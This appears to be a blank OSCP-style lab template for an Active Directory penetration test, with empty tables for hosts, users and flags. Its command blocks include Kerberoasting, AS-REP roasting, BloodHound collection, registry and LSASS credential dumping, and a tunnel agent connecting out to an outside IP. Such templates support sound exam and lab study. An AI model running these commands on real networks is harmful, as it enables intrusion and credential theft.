# Global enumeration

| Property              | Value |
| --------------------- | ----- |
| IPs                   |       |
| DC IP                 |       |
| Domain                |       |
AD enum commands
```bash
# Initial setup
ip1=aaaa; ip2=aaaa; ip3=aaaa; user='Username'; pass='Password'; dom=oscp.exam
echo "$user:$pass" >> initialcreds.txt
cat initialcreds.txt >> creds.txt
cut -d ':' -f 2 creds.txt >> passwords.txt

# Initial enum
nxc smb $ip1 $ip2 $ip3
nmap -T4 -sS $ip1 $ip2 $ip3
nmap -T4 -sS -p- -sV -oN nmap.txt $ip1 $ip2 $ip3

# Tunnel setup
ligolo_setup
sudo ip route add 10.10.10.0/24 dev ligolo

# SMB
nxc smb $ip1 $ip2 $ip3 -u $user -p $pass --shares
enum4linux-ng -A -u $user -p $pass $ip2
# ridenum $ip3 500 50000 $user $pass  # If we have no credentials yet

# LDAP
ip=$ip1
nxc ldap $ip -u $user -p $pass
ldapsearch -x -H ldap://$ip -b 'DC=oscp,DC=exam' -D "$user@$dom" -w $pass > ldapdump.txt
ldapfieldenum ldapdump.txt
nxc ldap $ip -u $user -p $pass --users | nxc_extract_usernames > users.txt
nxc ldap $ip -u $user -p $pass --groups | nxc_extract_groupnames > groups.txt
nxc_groupmems $ip $user $pass groups.txt

# AD auth attacks
impacket-GetNPUsers -dc-ip $ip1 -usersfile users.txt $dom/
impacket-GetUserSPNs $dom/$user:$pass -dc-ip $ip1 -request # -save -outputfile  svc_tgsrep_hash.txt

# BloodHound
## bloodhound-ce-python -d $dom -u $user -p $pass -dc $dchost --zip -c All -ns $ip
## nxc ldap $ip3 -u $user -p $pass --bloodhound -c All
.\SharpHound.exe -c All --ZipFileName bloodhound.zip  # as SYSTEM
```

General enum/exploit commands
```bash

```

Commands after ip2 post-exploitation
```bash
```

Persistence
```bash
```

BloodHound enum
- Targets:
- Outbound object control:

Misc enum notes
- Group memberships

Enum targets
- 
# IP2 (hostname2)

| Property         | Value |
| ---------------- | ----- |
| Ports (external) |       |
| Ports (internal) |       |
| Processes        |       |
| Services         |       |
| Users            |       |
Ports/services for enumeration
- SMB
- Placeholder

SMB
- Placeholder

Local (as "")
- Local users:
- Ports:
- Processes/services:
- Automated enum with PowerUp/SharpUp
- Interesting files

Remote commands
```bash
```

Local commands
```bash
whoami /priv
whoami /groups
net user
net localgroup
netstat -ano | sls LISTEN
get-process | select name,path

upload tools/ligolo_agent.exe agent.exe
./agent.exe -connect 192.168.45.223:8000 -ignore-cert
```

Post-exploitation
```bash
ls -R C:/Users

.\SharpHound.exe -c All --ZipFileName bloodhound.zip

reg save hklm\sam sam; reg save hklm\system system; reg save hklm\security security
impacket-secretsdump -sam sam -system system -security security -outputfile ip_hashes.txt LOCAL
lsassy -u Administrator -H $nt -o ip_lsassy $ip
```

# IP3 (hostname3)

| Property         | Value |
| ---------------- | ----- |
| Ports (external) |       |
| Ports (internal) |       |
| Processes        |       |
| Services         |       |
| Users            |       |
Ports/services for enumeration
- SMB
- Placeholder

SMB
- Placeholder

Local (as "")
- Local users:
- Ports:
- Processes/services:
- Automated enum with PowerUp/SharpUp
- Interesting files

Commands
```bash
whoami /priv
whoami /groups
net user
net localgroup
netstat -ano | sls LISTEN
get-process | select name,path
```


# Data
Users

| Username | Password | NTLM | Email | Comments |
| -------- | -------- | ---- | ----- | -------- |
|          |          |      |       |          |
|          |          |      |       |          |
|          |          |      |       |          |
|          |          |      |       |          |
|          |          |      |       |          |
|          |          |      |       |          |

# Summary of compromise
Steps
- Placeholder

# Exploitation commands
```bash
```

# Flags

|           | ip1 (hostname) | ip2 (hostname) | ip3 (hostname) |
| --------- | -------------- | -------------- | -------------- |
| local.txt |                |                |                |
| proof.txt |                |                |                |
# Lessons learned
